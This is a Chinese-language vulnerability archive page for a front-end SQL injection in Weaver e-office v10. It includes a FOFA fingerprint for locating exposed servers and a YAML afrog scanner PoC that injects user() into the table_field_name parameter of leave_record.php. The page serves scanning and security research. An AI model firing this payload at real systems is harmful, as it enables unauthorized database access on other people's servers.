---
title: 'e-office-v10-sql-inject: 泛微 eoffice v10 前台 SQL 注入'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: 泛微eoffice v10
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-office-v10-sql-inject.yaml
biupoc_url: https://poc.biu.life/ti/3AvWmiUso3mwKiyNeudrBn4PwO_VedeKeD6fRt5uMtIwr7SKP9l57lpf4QX_buM0bzVUho3bjCVJ5Z3GxkjlJq7BmXjT6n4qqWeyXPh2reE
references:
- https://stack.chaitin.com/vuldb/detail/a9869991-1036-41a0-91ba-1a9ef20cf13c
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEE-office-10%E6%8E%A5%E5%8F%A3leave_record.php%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17677375.html
- https://mrxn.net/jswz/eoffice-webservice-json-user-wsdl-sqli.html
- https://stack.chaitin.com/tool/detail/1260
- https://nosec.org/m/share/5010.html
- https://www.cnblogs.com/pursue-security/p/17778897.html
- https://mrxn.net/jswz/eoffice-webservice-json-online_person-online_person-wsdl-sqli.html
- https://blog.csdn.net/jd_cx/article/details/148164746
- https://x.threatbook.com/v5/article?threatInfoID=97758
---

# e-office-v10-sql-inject: 泛微 eoffice v10 前台 SQL 注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3AvWmiUso3mwKiyNeudrBn4PwO_VedeKeD6fRt5uMtIwr7SKP9l57lpf4QX_buM0bzVUho3bjCVJ5Z3GxkjlJq7BmXjT6n4qqWeyXPh2reE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：泛微eoffice v10
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: fid="2csJpuWtfTdSAavIfJTuBw=="进一步利用/验证方法，参考下面 reference 链接

## PoC

```yaml
id: e-office-v10-sql-inject

info:
  name: 泛微 eoffice v10 前台 SQL 注入
  author: 你是猪
  severity: high
  description: |
    fofa: fid="2csJpuWtfTdSAavIfJTuBw=="
    进一步利用/验证方法，参考下面 reference 链接
  reference:
    - https://www.hedysx.com/2777.html
  tags: ecology,sqli
  created: 2024/02/21

rules:
  r0:
    request:
      method: GET
      path: /eoffice10/server/ext/system_support/leave_record.php?flow_id=1&run_id=1&table_field=1&table_field_name=user()&max_rows=10
    expression: response.status == 200 && response.body.bcontains(b'<p>未找到相关数据</p>')
expression: r0()
```

独立文件：[`pocs/2025/2025_e-office-v10-sql-inject-泛微-eoffice-v10-前台-sql-注入.yaml`](../../pocs/2025/2025_e-office-v10-sql-inject-泛微-eoffice-v10-前台-sql-注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-office-v10-sql-inject.yaml
- https://stack.chaitin.com/vuldb/detail/a9869991-1036-41a0-91ba-1a9ef20cf13c
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEE-office-10%E6%8E%A5%E5%8F%A3leave_record.php%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17677375.html
- https://mrxn.net/jswz/eoffice-webservice-json-user-wsdl-sqli.html
- https://stack.chaitin.com/tool/detail/1260
- https://nosec.org/m/share/5010.html
- https://www.cnblogs.com/pursue-security/p/17778897.html
- https://mrxn.net/jswz/eoffice-webservice-json-online_person-online_person-wsdl-sqli.html
- https://blog.csdn.net/jd_cx/article/details/148164746
- https://x.threatbook.com/v5/article?threatInfoID=97758
